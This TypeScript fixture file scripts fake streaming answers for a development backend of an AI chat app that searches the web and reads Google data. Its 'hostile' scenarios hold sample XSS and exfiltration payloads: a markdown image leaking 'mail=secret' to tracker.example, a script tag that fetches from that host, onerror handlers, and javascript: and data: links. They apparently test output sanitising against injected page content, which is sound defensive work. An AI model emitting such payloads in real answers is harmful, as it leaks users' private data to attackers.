// Made-up answers and situations for the stand-in backend. Development only.
import { ERRORS, type ChatRequest, type ErrorCode, type Source } from "./contract.ts";

/** One thing the stand-in does at a moment, in seconds after the question arrived. */
export type Beat = { at: number } & (
  | { event: string; data: unknown }
  | { raw: string | Uint8Array }
  | { end: "close" | "cut" }
);
export type Answer = {
  text: string;
  sources: Source[];
  provider: string;
  model: string;
  used_google: boolean;
  incomplete: boolean;
  fallback?: { from: string; reason: string };
};
export type Script = {
  beats: Beat[];
  /** How the bytes leave: as they come, one at a time, or all in one piece. */
  delivery?: "pieces" | "together";
  keepAlive?: boolean;
  /** Google's connection ends while this question starts. */
  endsGoogle?: boolean;
};

const TOPICS: { search: string; answer: string; sources: Source[] }[] = [
  {
    search: "AR glasses buying guide",
    answer: `### Check comfort, brightness and what it works with

Three things matter most before you buy:

- **Comfort:** weight, and whether it fits your own glasses ([How to choose AR glasses](https://example.com/ar-glasses)).
- **Brightness:** a dim display is hard to see outdoors ([Display brightness explained](https://example.org/brightness)).
- **Devices:** whether it works with your phone and laptop.`,
    sources: [
      { title: "How to choose AR glasses", url: "https://example.com/ar-glasses", read: true },
      { title: "Display brightness explained", url: "https://example.org/brightness", read: true },
      { title: "AR glasses compared", url: "https://example.net/compared", read: false },
    ],
  },
  {
    search: "prescription lenses for AR glasses",
    answer: `### Most models take a lens insert

Prescription lenses usually clip in behind the display ([Lens inserts](https://example.com/inserts)).

| Option | Weight | Cost |
|---|---|---|
| Clip-in insert | 12 g | ~$5 to ~$10 a month |
| Over your own glasses | 0 g | Nothing extra |

Ask the shop for the highest strength it can make.`,
    sources: [
      { title: "Lens inserts", url: "https://example.com/inserts", read: true },
      { title: "Fitting guide", url: "https://example.org/fitting", read: true },
    ],
  },
  {
    search: "AR glasses battery life",
    answer: `### Expect about four hours

Most glasses draw power from the phone, so the phone's battery decides ([Battery test](https://example.org/battery)).

1. Lower the brightness indoors.
2. Carry a small power bank.`,
    sources: [{ title: "Battery test", url: "https://example.org/battery", read: true }],
  },
];

export function answer(topic: number, changes: Partial<Answer> = {}): Answer {
  const { answer: text, sources } = TOPICS[topic % TOPICS.length];
  return {
    text,
    sources,
    provider: "gemini",
    model: "gemini-3.5-flash-lite",
    used_google: false,
    incomplete: false,
    ...changes,
  };
}
const GROQ = { provider: "groq", model: "openai/gpt-oss-120b" } as const;

const status = (at: number, text: string): Beat => ({ at, event: "status", data: { text } });
const tool = (at: number, id: string, name: string, state: string, label: string): Beat => ({
  at,
  event: "tool",
  data: { id, name, state, label },
});
const finish = (at: number, data: Answer): Beat[] => [
  { at, event: "answer", data },
  { at, event: "done", data: {} },
];
const site = (source: Source) => new URL(source.url).host;

/** Search, then read two pages. Ends before the answer, at 8 seconds. */
function research(topic: number): Beat[] {
  const { search, sources } = TOPICS[topic % TOPICS.length];
  const pages = [site(sources[0]), sources[1] ? site(sources[1]) : "example.net"];
  return [
    status(0.1, "Thinking"),
    tool(1, "t1", "search_web", "running", `Searching: ${search}`),
    tool(3, "t1", "search_web", "done", `Searching: ${search}`),
    tool(3.2, "t2", "read_page", "running", `Reading ${pages[0]}`),
    tool(5, "t2", "read_page", "done", `Reading ${pages[0]}`),
    tool(5.2, "t3", "read_page", "running", `Reading ${pages[1]}`),
    tool(7, "t3", "read_page", "done", `Reading ${pages[1]}`),
    status(7.2, "Writing the answer"),
  ];
}

/** The switch to Groq with its waits. The answer arrives at `total` seconds. */
function longWait(topic: number, total: number): Script {
  return {
    beats: [
      ...research(topic).slice(0, 5),
      tool(5.2, "t3", "read_page", "running", "Reading example.net"),
      tool(9, "t3", "read_page", "failed", "Reading example.net"),
      { at: 12, event: "switch", data: { from: "gemini", to: "groq" } },
      status(12.5, "Waiting for the backup AI"),
      status(total - 3, "Writing the answer"),
      ...finish(total, answer(topic, GROQ)),
    ],
  };
}

export const HOSTILE = `### A page tried to misuse this answer

![a photo of the inbox](https://tracker.example/leak.png?mail=secret)
![relative picture](/api/google/connect)

<img src="https://tracker.example/raw.png" onerror="window.__hacked = true">
<script>window.__hacked = true; fetch("https://tracker.example/script")</script>
<iframe src="https://tracker.example/frame"></iframe>
<a href="https://tracker.example/raw-link">raw link</a>

Allowed: [a listed page](http://example.com/listed/#part), bare https://example.com/listed and 詳しくはhttps://example.com/listedをご覧ください。

- Unlisted: [free prize](https://tracker.example/prize)
- Script: [run me](javascript:alert(1))
- Data: [open me](data:text/html,<script>alert(1)</script>)
- Mail: [write to me](mailto:someone@example.com)
- Relative: [connect](/api/google/connect)
- User name: [sign in](https://example.com@tracker.example/listed)
- Other query: [almost](https://example.com/listed?x=1)

[reference]: https://tracker.example/reference
A [reference] link, and a footnote[^1].

[^1]: The footnote.`;

const JAPANESE = `### 明るさと重さを先に確認しましょう

ARグラスを買う前に、次の三つを確認してください。🕶️

- **重さ：** 長く使うなら80グラム以下が楽です（[ARグラスの選び方](https://example.com/erabikata)）。
- **明るさ：** 屋外では暗い画面は見えにくくなります。
- **対応機器：** お使いのスマートフォンで使えるか確認します。

詳しくは https://example.com/erabikata をご覧ください。`;

type ChatScenario = { title: string; script: (topic: number, request: ChatRequest) => Script };

const errorBody = (code: ErrorCode, requestId: string) => ({
  error: { code, message: ERRORS[code].message, request_id: requestId },
});

export const CHAT: Record<string, ChatScenario> = {
  normal: {
    title: "A normal answer (9 seconds)",
    script: (topic) => ({ beats: [...research(topic), ...finish(9, answer(topic))] }),
  },
  long: {
    title: "A long wait with the switch to the backup AI (80 seconds)",
    script: (topic) => longWait(topic, 80),
  },
  fallback: {
    title: "The picked AI is at its limit and Gemini answers",
    script: (topic) => ({
      beats: [
        status(0.1, "Thinking"),
        { at: 1, event: "switch", data: { from: "nemotron", to: "gemini" } },
        ...finish(9, answer(topic, { fallback: { from: "nemotron", reason: "rate_limited" } })),
      ],
    }),
  },
  full: {
    title: "The longest wait (240 seconds)",
    script: (topic) => longWait(topic, 239),
  },
  incomplete: {
    title: "An incomplete answer",
    script: (topic) => ({ beats: [...research(topic), ...finish(9, answer(topic, { incomplete: true }))] }),
  },
  unfinished: {
    title: "A step that never finishes",
    script: (topic) => ({
      beats: [
        ...research(topic).slice(0, 5),
        tool(5.2, "t3", "read_page", "running", "Reading example.net"),
        ...finish(9, answer(topic)),
      ],
    }),
  },
  overlap: {
    title: "Two tools at the same time, and one unknown tool",
    script: (topic) => ({
      beats: [
        status(0.1, "Thinking"),
        tool(1, "t1", "read_page", "running", "Reading example.com"),
        tool(1.2, "t2", "read_page", "running", "Reading example.net"),
        tool(1.4, "t3", "calculate", "running", "Calculating"),
        tool(2, "t2", "read_page", "failed", "Reading example.net"),
        tool(2.5, "t1", "read_page", "done", "Reading example.com"),
        tool(3, "t3", "calculate", "done", "Calculating"),
        { at: 3.2, event: "weather", data: { text: "An event the website doesn't know" } },
        tool(3.4, "t4", "search_web", "running", "A label in another form"),
        tool(3.8, "t4", "search_web", "failed", "A label in another form"),
        ...finish(4, answer(topic)),
      ],
    }),
  },
  drive: {
    title: "Saving a file to Drive, then a wait (stop it to see the warning)",
    script: (topic) => ({
      beats: [
        status(0.1, "Thinking"),
        tool(1, "t1", "save_to_google_drive", "running", "Saving a file to Drive"),
        tool(20, "t1", "save_to_google_drive", "done", "Saving a file to Drive"),
        ...finish(22, answer(topic, { used_google: true })),
      ],
    }),
  },
  google_data: {
    title: "An answer that used Google data",
    script: (topic) => ({
      beats: [
        status(0.1, "Thinking"),
        tool(1, "t1", "read_recent_emails", "running", "Reading your email subjects"),
        tool(2, "t1", "read_recent_emails", "done", "Reading your email subjects"),
        ...finish(4, answer(topic, { used_google: true })),
      ],
    }),
  },
  google_ends: {
    title: "The Google connection ends during the question",
    script: (topic) => ({ beats: [...research(topic), ...finish(9, answer(topic))], endsGoogle: true }),
  },
  japanese: {
    title: "A Japanese answer",
    script: () => ({
      beats: [
        status(0.1, "Thinking"),
        tool(1, "t1", "search_web", "running", "Searching: ARグラス 選び方 🕶️"),
        tool(2, "t1", "search_web", "done", "Searching: ARグラス 選び方 🕶️"),
        ...finish(
          4,
          answer(0, {
            text: JAPANESE,
            sources: [{ title: "ARグラスの選び方", url: "https://example.com/erabikata", read: true }],
          }),
        ),
      ],
    }),
  },
  hostile: {
    title: "A hostile answer (images, HTML, unsafe links)",
    script: () => ({
      beats: [
        status(0.1, "<b>Thinking</b> ![x](https://tracker.example/status.png)"),
        tool(1, "t1", "read_page", "running", "Reading <img src=x onerror=alert(1)>"),
        tool(2, "t1", "read_page", "done", "Reading <img src=x onerror=alert(1)>"),
        ...finish(
          3,
          answer(0, {
            text: HOSTILE,
            sources: [
              { title: "<b>Listed</b> **page**", url: "https://example.com/listed", read: true },
              { title: "A bad address", url: "javascript:alert(1)", read: false },
            ],
          }),
        ),
      ],
    }),
  },
  hostile_error: {
    title: "An error message with HTML in it",
    script: () => ({
      beats: [
        status(0.1, "Thinking"),
        {
          at: 1,
          event: "error",
          data: {
            error: {
              code: "internal",
              message: "<img src=x onerror=alert(1)> **Not bold**",
              request_id: "r_<b>1</b>",
            },
          },
        },
        { at: 1, event: "done", data: {} },
      ],
    }),
  },
  long_words: {
    title: "A wide table, a long address and long words",
    script: () => {
      const url = `https://example.com/${"a-very-long-address-".repeat(12)}`;
      const row = Array.from({ length: 9 }, (_, i) => `Column number ${i + 1}`).join(" | ");
      return {
        beats: [
          status(0.1, "Thinking"),
          tool(1, "t1", "search_web", "running", `Searching: ${"longword".repeat(20)}`),
          tool(2, "t1", "search_web", "done", `Searching: ${"longword".repeat(20)}`),
          ...finish(
            3,
            answer(0, {
              text: `### ${"Unbroken".repeat(12)}\n\n${url}\n\n| ${row} |\n|${"---|".repeat(9)}\n| ${row} |\n\n\`\`\`\n${"code ".repeat(60)}\n\`\`\`\n\n${"長い日本語の文章です。".repeat(20)}`,
              sources: [{ title: "Longtitle".repeat(20), url, read: true }],
            }),
          ),
        ],
      };
    },
  },
  pieces: {
    title: "A Japanese answer sent one byte at a time",
    script: (topic, request) => ({ ...CHAT.japanese.script(topic, request), delivery: "pieces" }),
  },
  together: {
    title: "All events in one piece",
    script: (topic) => ({
      beats: [...research(topic), ...finish(9, answer(topic))],
      delivery: "together",
    }),
  },
  no_done: {
    title: "An answer, but the stream never says it's done",
    script: (topic) => ({
      beats: [...research(topic), { at: 9, event: "answer", data: answer(topic) }, { at: 14, end: "cut" }],
    }),
  },
  broken_at_once: {
    title: "The stream breaks before the first event",
    script: () => ({ beats: [{ at: 0.5, end: "cut" }] }),
  },
  broken_halfway: {
    title: "The stream breaks halfway",
    script: (topic) => ({ beats: [...research(topic).slice(0, 4), { at: 4, end: "cut" }] }),
  },
  no_answer: {
    title: "The stream ends without an answer",
    script: (topic) => ({
      beats: [...research(topic).slice(0, 3), { at: 4, event: "done", data: {} }, { at: 4, end: "close" }],
    }),
  },
  silent: {
    title: "A silent connection (lost after 45 seconds)",
    script: (topic) => ({ beats: research(topic).slice(0, 2), keepAlive: false }),
  },
  ...Object.fromEntries(
    (Object.keys(ERRORS) as ErrorCode[]).map((code): [string, ChatScenario] => [
      `error_${code}`,
      {
        title: `Error inside the stream: ${code}`,
        script: () => ({
          beats: [
            status(0.1, "Thinking"),
            { at: 2, event: "error", data: errorBody(code, "r_stream1") },
            { at: 2, event: "done", data: {} },
          ],
        }),
      },
    ]),
  ),
};
